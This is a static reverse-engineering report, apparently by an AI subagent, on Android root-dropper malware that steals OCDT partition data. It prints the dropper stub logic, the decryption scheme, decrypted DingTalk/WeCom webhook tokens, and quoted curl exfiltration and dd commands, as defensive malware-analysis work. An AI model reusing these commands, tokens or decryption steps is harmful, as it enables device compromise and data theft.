# 闪存清理 v5.5.1 —— 独立复现逆向验证报告

> 分析者：逆向子代理（独立复现）｜时间：2026-12-02
> 约束：**全程只读静态分析，未执行样本**（未 chmod、未 push、未 adb run）。
> 方法论：`<PROJECT>\逆向方法论.md`（文件名被私有区字符破坏，实际路径见附录）。
> 复现产物：本报告目录下 `subagent_stub.bin`、`subagent_stage2.bin` 及 `_re_*.py/sh` 脚本。

---

## 0. 结论摘要

| 项 | 结果 |
|---|---|
| 是否新样本 | **否**。SHA256 = `8246c1ea…80a2e`，与已分析文件逐字节同一文件 |
| 核心结论复现 | **全部独立复现成功**：三层壳、xor 解密、7 组 C2、反调试、勒索文案、白名单——逐字节/逐项一致 |
| 新增发现 | ① 配置表实为 **14 条**解密项（非 7 条）；② 白名单序列号是 **.rodata 明文 ASCII**（已给出精确偏移，纠正旧报告的 VA 笔误）；③ `20260626_150008` 实为内嵌音频 ID3 标签，非编译时间；④ **91安全清理.sh 是不同家族**（裸 ELF + PocketBase C2 + 自拍采集）；⑤ Downloads 另有 9 个同类 root 投放样本线索 |
| 意外/需上报 | 91 样本的 C2 `smscloud-p7t2.web.zaka.live` 与 `?bot=` 中继是**全新 IOC**；另有多个未分析的同类样本 |

---

## 1. 第 0 层：样本身份确认

```
文件：<DOWNLOADS>\闪存清理_v5.5.1版本.sh
大小：7,347,340 字节
SHA256：8246c1ea8791462627f71cf88545a474407cb63a0587a014b1c6cbfd89580a2e  ← 与已知值完全一致
MD5   ：8a113796d99b3da358e1e2ca8aca67cc
file  ：a /system/bin/sh script executable (binary data)
```

**判定：不是新版本，就是此前分析过的同一文件。** 因此本次任务性质为「独立复现验证 + 补充发现」，而非新样本首发分析。

Shell 存根原文（`xxd -l 400`，偏移 0x0000–0x00e0）：

```
0x0000  23 21 2f 73 79 73 74 65 6d 2f 62 69 6e 2f 73 68 0a  "#!/system/bin/sh\n"
0x0010  ...
0x003f  73 6b 69 70 3d 32 32 36 0a                            "skip=226\n"   ← 0x43 处
0x0050  ... 74 61 69 6c 20 2d 63 20 2b 24 73 6b 69 70 ...     "tail -c +$skip"
0x00b0  ... 2f 73 79 73 74 65 6d 2f 62 69 6e 2f 6c 69 6e 6b  "/system/bin/linker64"
0x00d0  65 72 36 34 ... 65 78 65 63 20 24 78 2e 70 ...        "exec $x.p"
0x00e0  0a 1f 8b 08 00 00 00 00 00 00 03 ...                   ← gzip magic @ 0x00e1 = 225 (1-based 226)
```

- `tail -c +226` ⇒ 1-based 第 226 字节 ⇒ **0-based 偏移 225**，该处确为 `1f 8b 08`（gzip）。
- 首条命令 `[ "$(id -u)" = 0 ] || exec su -c "sh '$0' \$*"`：第一次运行即强制 su 提权。

---

## 2. 第 1–2 层：剥壳与解密（独立复现）

### 2.1 gzip → stage-1 stub

独立脚本 `_re_layer1.py`：从 `raw[225:]` 用 Python `gzip.GzipFile` 解压（**未执行任何命令**），得：

```
长度     ：8,785,112 字节
SHA256   ：249b53e0e27e81102424c567257d7dc6999f2c32e3dad445573acddec9b02159  （与旧报告一致）
ELF magic：7f 45 4c 46 02 01 01 00 ...
e_type=3(ET_DYN)  e_machine=183(AArch64)  e_entry=0xd38  e_phoff=64  e_shoff=9648
```

分块 1MB Shannon 熵：`0x0=7.8721`，`0x100000=7.9916`，`0x200000=7.9901`，`0x300000=7.9676`，`0x400000=7.9550`，`0x500000=7.9100`，`0x600000=7.9343`，`0x700000=7.9047`，尾块 `7.4102`。
→ 除首尾（ELF 头/节表）外全段 7.87–7.99，符合「明文仅 stub 头 + 其余加密体」判断。

### 2.2 stub → 8.77MB 主载荷（stage2）

头部结构在 stub 文件偏移 **0x2250**（对应 Ghidra VA 0x4250 + image base 差，见 2.4 注），272 字节：

```
@0x2250 magic  93 2f c7 1a 5e b4 08 d6 73 af 41 e2 6c 19 88 f5
@0x2260 u32=4（版本/算法号）, u32=7
@0x2268 key32  9e f0 70 0b 1f 38 d5 05 88 3a e3 4b 4e 25 1c 47 59 a5 b9 9e 6f 96 5d 48 23 af ec 3b bc f3 30 23
@0x22f8 u64 data_offset = 0x2BB0 (11,184)
@0x2300 u64 data_len    = 8,773,928
@0x2308 u64 同上
```

独立验证的 salt/ctx 明文串（均直接取自 stub 字节，非照抄脚本）：

```
@0x08e5  "lnp:anchor/elf-head"                       （19B，salt）
@0x0a1c  "imgui:5.5.1/GetGlyphRangesChineseFull"      （37B）
@0x0a42  "font:stbtt/BakeFontBitmap@2x"               （28B）
@0x0a5f  "render:blur-radius/clamp=120"               （28B）
@0x0a7c  "surface:ANativeWindow/format=RGBA_8888"     （38B）
```

四段 ctx = SHA256(上述串)[0:8] 拼接，与「直接对 stub[o:o+n] 取 SHA256」结果**逐字节相同**（已断言）。

解密算法（独立实现 `_re_layer2.py`）：

```
H   = SHA256(ct[0:64] || "lnp:anchor/elf-head")
pad = key32 ⊕ H ⊕ ctx
plain[i] = ct[i] ⊕ (i & 0xFF) ⊕ pad[i % 32]
```

复现结果：

```
ct 起点 0x2BB0，长度 8,773,928；ct 首16=3d 9b 74 89 ...
H   = 403f7bfd8e6a5e39b897b79fcc3fd25ff20f3c5a7be108853d3e145f89c416c1
pad = 42df3accbcb5b60718d1941b2a727122f4801d38d6f4727f86d7002ed1b7a351
out 首16 = 7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00   ✅ ELF
主载荷 SHA256 = 4af4eecbba7d03f28360a69875b34078d0dded2ac9b2e951347d4fe7b188678e  ✅ 与旧报告一致
```

主载荷 ELF（readelf 原生 VA，无 Ghidra 重定位）：`ET_DYN / AArch64 / entry 0x451000`，10 个 phdr，25 个 shdr。
关键节：` .text @0x451000 size 0x39c424`、`.rodata @0x87100 size 0x3090ec`、`.data.rel.ro @VA 0x7f2910 → file 0x7ee910 size 0x5c1d8`、`.data @VA 0x8549f0 → file 0x84c9f0`。
依赖：libc / libdl / liblog / libandroid / libm / libEGL / libGLESv2 / libGLESv3（libcurl/OpenSSL 为静态链接，故不在 NEEDED）。

> **地址口径注**：旧报告用 Ghidra image base `0x100000`，故其 VA = 本报告 readelf VA + `0x100000`（例：`.data.rel.ro` 0x7f2910 → 0x8f2910）。本报告所有偏移均为**文件偏移**或 **readelf 原生 VA**，二者不可混用。

### 2.3 嵌套 70KB 截图/UI 模块（第三层，独立复现）

在 stub（= payload.elf）中另有独立加密段：

```
密钥 @0x35cbf0 (32B) = 029f7a8cfcf5f6475891d45b6a323162b4c05d7896b4323fc697406e91f7e311
密文 @0x84f7f0，长度 70,888 B
算法 out[i] = in[i] ⊕ (i & 0xFF) ⊕ K[i & 0x1F]
产物 SHA256 = ad6989e5f7185521bca1c750f0a455e901ac7dd28cb6525783bae99ba5308b1f
```

与 `audit-demo/stage2_DECRYPTED.elf` **逐字节完全相同**（已断言）。该模块含 `android::ScreenshotClient::captureDisplay`、`SurfaceComposerClient`、fork/execvp，**无网络代码**——这解释了早期 strace 动态分析为何得出「无上传」错误结论（见 3.2）。

---

## 3. 第 3 层：字符串与情报挖掘（独立复现）

### 3.1 C2 配置解密（自写解码器，非调用旧脚本）

依据方法论 8.8 节伪代码独立实现 `_re_layer3b.py`，关键参数：

```
sigma 表 @0x11c384（8×u32 两两异或）→ [0x8e1f3a57, 0xc49d2e16, 0x6b72d8a3, 0x15cf9b4d]
RELA 表 @0x32c8，size 0x82098，24B/项，共 22,193 项（R_AARCH64_RELATIVE 提供密文指针）
配置基址 readelf VA 0x7f3640，步距 0x20，长度 = u16@+8 ⊕ u16@+0x17
状态初值 s0=σ0⊕k0⊕"expa"(0x61707865) … s3=σ3⊕k3⊕"et c"(0x6b206574)
混合常量：TEA 0x9e3779b9、murmur3 0x85ebca6b；poll=0x5A（调试时）
```

**独立解出 14 条配置**（旧报告称「7 组」，实为 7 个逻辑通道 + 辅助项；详见第 4 节）：

| readelf VA | len | 解密内容 |
|---|---|---|
| 0x7f3640 | 114 | `https://oapi.dingtalk.com/robot/send?access_token=c7eabea399c426c3f65167a94ead4bec8803cdb0d32a98b654a35bc8cccc879f` |
| 0x7f3680 | 4 | `2026` ← 钉钉机器人关键词/暗号 |
| 0x7f36a0 | 114 | `https://oapi.dingtalk.com/robot/send?access_token=58a7620281eec14a8304bd58e53f6d81f45f2c8d0dc3cecaa5b635cab52c5c6a` |
| 0x7f36c0 | 67 | `SECccb157782915d8d67cf5edd815f4da7ede01189b023e00200015c2f315f989f2` ← 钉钉加签密钥 |
| 0x7f3700 / 0x7f3720 | 89 / 107 | 企业微信 `send` / `upload_media`，key `9ccbdc0b-b329-4849-8970-233ba41ca2fc` |
| 0x7f3740 / 0x7f3760 | 89 / 107 | 企业微信 key `9a9d8b55-4c66-4a42-b628-39794863e898` |
| 0x7f3780 / 0x7f37a0 | 89 / 107 | 企业微信 key `9751aeed-95f2-47ec-89d5-2cbdc4e123c3` |
| 0x7f37c0 / 0x7f37e0 | 89 / 107 | 企业微信 key `a1280eb4-f59c-461c-91f5-4532390aa605` |
| 0x7f3800 / 0x7f3820 | 89 / 107 | 企业微信 key `893c3479-6408-4a7c-ab6d-c460a8f48e7b` |

完整 URL 形如 `https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=<key>` 与 `…/upload_media?key=<key>&type=file`。

上传协议：先 `POST upload_media` 取 `media_id` → 再 `POST send` 发 `{"msgtype":"file","file":{"media_id":"…"}}`，借正规办公 IM webhook 规避封禁。

### 3.2 反调试机制（字节级证据）

| 字符串 | 文件偏移 | 作用 |
|---|---|---|
| `/proc/self/status` | 0x8a941 | 读 TracerPid |
| `TracerPid:` | 0x8ec27 | 检测调试器 |
| `LD_PRELOAD` | 0x98e58 | 检测注入 |
| `/dev/qemu_pipe` | 0x98e63 | 检测模拟器/沙箱 |

独立复现污染行为：`decrypt(va, debug=True)` 首条输出为 `322e2e2a29607575353b2a3374…`（乱码），而正常输出为合法 URL → **确认「静默失败」诱捕成立**。这解释了早期动态 trace 未见 C2 的原因：strace 触发 TracerPid 检测，配置被搅成乱码。

### 3.3 勒索文案 / 擦除 / 白名单（字节级证据）

```
勒索原文 @0x95552（UTF-8 明文）：
  "您的ocdt已经被我们获取 若恢复请购买ocdt"
  （此前测试误判为「混淆串」，实为连续无 NUL 分隔的 UTF-8 串块，strings 默认只认 ASCII 才漏掉）
擦除/进度  @0x8ea35 "正在擦除："  @0x11c2e6 "通用多线程擦除"（C++ Itanium ABI 中文函数名泄漏）
白名单提示 @0xa09e3 "白名单用户，程序已自动退出"
VPN 检测   @0xb02b8 "[系统] 检测到 VPN 连接，请断开后重试"
           @0xb7dc4 "[采集] 检测到 VPN 网卡，跳过信息上报"
OCDT 提取  @0xb1eab "//dev/block/by-name/ocdt"  @0x974a3 "/dev/block/by-name/ocdt"
           @0xb01b2 "OCDT分区提取失败"  @0xb5b73 "setenforce 0 >/dev/null 2>&1"
上报       @0x9ec3a "统计上报：正常"
购买页     @0xa25dc "am start -a android.intent.action.VIEW -d 'https://shop.4ia.cn/shop/linuxnhe' >/dev/null 2>&1"
```

**白名单 10 个序列号（新发现：.rodata 明文 ASCII，非加密）**，独立扫描得到的精确文件偏移：

```
1443601378        @0xa263a   （紧邻购买页 am start 串之后）
IFEUW8PZ5P8LWOMR  @0xb9be4
3B658900ZM000000  @0xb5c46
3262026302        @0xc39dc
1894477256        @0x97353
1346531955        @0x98e4d
onmzbuxonfugjrm   @0x9acbb
pv4ppve67pbqem85  @0x9ec50   （旧报告曾误判为 API key，实为白名单项）
224996593         @0xb3ca2
2952010757        @0xbbce8
```

### 3.4 域名 / 网络 IOC

- 勒索购买页：`https://shop.4ia.cn/shop/linuxnhe`（明文 @0xa25dc）
- 关联域名：`4ia.cn`、`linuxnhe.top`（与落地目录 `/data/linuxnhe/`、`/data/linuxnhe/tenxun` 同名）
- 连通性靶子（**非 C2**）：`124.237.178.35`、`124.237.178.212`、`223.5.5.5`、`180.101.50.242`、`www.baidu.com`

---

## 4. 与已有分析的差异 / 新发现

1. **配置条目数纠正**：旧报告称「7 组 32 字节结构 / `FUN_005ba960(v,7)`」。独立解密实际得到 **14 条有效配置**：10 条企业微信 URL（5 个 key × send/upload_media）+ 2 条钉钉 token + `2026` 关键词 + `SEC` 加签密钥。「7」应理解为 7 个逻辑外传通道（5 微信 + 2 钉钉），而非配置结构条数。
2. **白名单存储位置纠正**：旧 `STAGE2_REVERSE.md` 写「`.data.rel.ro @0x95faf8`」——该 VA 超出文件范围（文件仅 0x85e508），应为笔误。实测 10 个序列号是 **.rodata 明文 ASCII**，精确文件偏移见 3.3。
3. **`20260626_150008` 不是编译时间戳**：@0xcaf6b，上下文为 `TSSE…Lavf59.27.100`，是内嵌音频文件的 ID3/FFmpeg 标签。同理 @0x98204 `built on: Tue Mar 17 13:07:08 2026 UTC` 是 OpenSSL 库构建串。二者均不可当作恶意软件编译时间；真正的 `2026` 暗号来自配置表 @0x7f3680。
4. **三方交叉印证**：本次独立解出的 70KB 嵌套模块与 `audit-demo/stage2_DECRYPTED.elf` 逐字节一致；独立解出的主载荷与 `other-analysis/04_样本/stage2.bin` SHA256 一致；独立解密的 C2 与 `C2-IOC.txt` 全部一致。**静态结论可信度高于被反调试污染的 strace 动态结论**。
5. **中文串被漏掉的原因**：`strings` 默认只匹配 ASCII 可打印字符，而本样本中文为连续 UTF-8 无 NUL 分隔，须用 UTF-8 解码扫描（本次 103 条候选串块，其中含全部关键文案）。
6. **地址口径**：Ghidra 报告 VA = readelf VA + 0x100000（image base）。跨报告比对时须先归一。

---

## 5. 附加：`91安全清理.sh` 快速比对（第 0–1 层 + 关键差异）

```
SHA256：a662874d767eed292189aa74e52e59848f482f7f89ef7253c3dddbba2b524d23
大小  ：3,520,176 字节
file  ：ELF 64-bit LSB pie executable, ARM aarch64, interpreter /system/bin/linker64, stripped
```

**判定：不是同一家族**（不是 shell 自解压包，无 gzip 段，无 `lnp:anchor`、无 `4ia.cn`/`linuxnhe`/`qyapi`/`dingtalk`/`setenforce`/白名单/擦除串）。但**作案动机同族**（都盯 OCDT）：

| 差异点 | 闪存清理 v5.5.1 | 91安全清理 |
|---|---|---|
| 投放形态 | shell dropper + gzip + 三层 ELF | **裸 ELF 单文件**（e_entry 0x2b13f0，10 phdr） |
| OCDT 手法 | 读整分区 4K 循环 + dd 兜底 | `dd if=/dev/block/by-name/ocdt bs=1M count=8 \| md5sum \| cut -d' ' -f1`（**取 MD5 指纹**）@0x129cd；`dd … of=` @0x12d30；`/data/local/tmp/ocdt.bin` @0x142f5 |
| C2 通道 | 企业微信 ×5 + 钉钉 ×2 | **PocketBase REST API**：`https://smscloud-p7t2.web.zaka.live/api/collections/p_world/records` @0x14086 |
| 回传方式 | libcurl 静态链接 + webhook | 外部 `curl` 命令：`curl -sS -k -m 30 -X POST '%s?bot=%s' -F 'from_id=bot' …` @0x15daa / @0x18cd3；JSON 版 @0x17b8a；`[upload] %s resp=%.260s` @0x1911c |
| 独有采集 | 支付宝/微信/QQ/快手/SIM/GPS | **自拍**：`/data/local/tmp/fj_selfie.png` @0x11cb0、`[selfie] %s` @0x12a3b、`selfie=%s` @0x197b3；`android_id` @0x17eab；`libOpenSLES.so`（录音） |
| 其他 | ImGui/EGL/GLES | ImGui/EGL/GLES3 + OpenSLES；`4/5 ocdt` 进度串 @0x13fee |

→ 高度疑似**同一黑产生态的平行/竞争工具链**（同样偷 OCDT、同样收集隐私，但基础设施、外传通道、打包方式完全不同）。建议将 `smscloud-p7t2.web.zaka.live` 与 `?bot=` 中继模式作为**新 IOC** 单独上报。

**额外线索（仅头部 triage，未深入分析）**：Downloads 下另有 9 个 `.sh` 样本，头部均为 `if [ "$(id -u)" …`（root 提权投放器形态）、全文件熵约 7.99：`全网唯一不封号内核.sh`、`格机_v5.2.9版本 (1).sh`、`解决临时root重启问题.sh`、`解决手机可以开机bug.sh`、`解决手机掉帧卡顿问题.sh`、`解决手机能滑动屏幕问题.sh`、`贫民窟纯C.sh`、`贫民窟纯C (1).sh`、`锁机.sh`、`锁机 (1).sh`。其中后两组各为**完全相同的重复文件**（SHA256 分别 `e518a1e5…` / `189af192…`）。建议 lead 评估是否纳入后续批次分析。

---

## 6. 未做 / 不确定事项（诚实说明）

1. **未执行样本**：严格遵守只读静态分析；未做 Ghidra 反编译（本机无 NAS 访问，且已有完整 Ghidra 报告可直接交叉印证）。第 4 层（Ghidra）与第 5 层（动态）均未独立复现，引用的是已有报告的结论。
2. **C2 存活未测**：本次未对 7 组 C2 做网络探测（已有报告的存活实测非本次工作）。
3. **91 样本只做第 0–1 层 + 明文串**：未剥任何壳（它无壳）、未解密、未反编译；其 `?bot=%s` 的 base URL 未在明文串中找到，推测运行时拼接或加密存储，**未能定位**。
4. **白名单数组指针表**：只确认了 10 个明文串的位置，未独立还原 `FUN_005ab630` 的比较逻辑（引用旧报告）。
5. **中文串数量**：本次 UTF-8 扫描得 103 条候选**串块**（连续无分隔），旧报告称 368 条唯一串——口径不同（串块 vs 按语义切分），未逐条对齐。
6. **其他 9 个样本**：仅做文件头/熵/哈希 triage，未剥壳、未定性。

---

## 附录：本次独立复现脚本与产物

| 文件 | 作用 |
|---|---|
| `_re_layer0.sh` | 身份/头部 |
| `_re_layer1.py` | gzip 剥壳、熵、stub 头 → `subagent_stub.bin` |
| `_re_layer2.py` | stage2 解密 → `subagent_stage2.bin` |
| `_re_layer3.sh` / `_re_layer3b.py` | readelf/strings、自写配置解密器 |
| `_re_nested.py` | 70KB 嵌套模块解密交叉验证 |
| `_re_utf8.py` / `_re_offsets.py` | UTF-8 串扫描、精确偏移 |
| `_re_91.sh` / `_re_91b.sh` / `_re_91c.sh` / `_re_family_scan.py` | 91 样本与同目录样本 triage |

> 方法论文件见 tools/methodology.md（随本项目附带）。
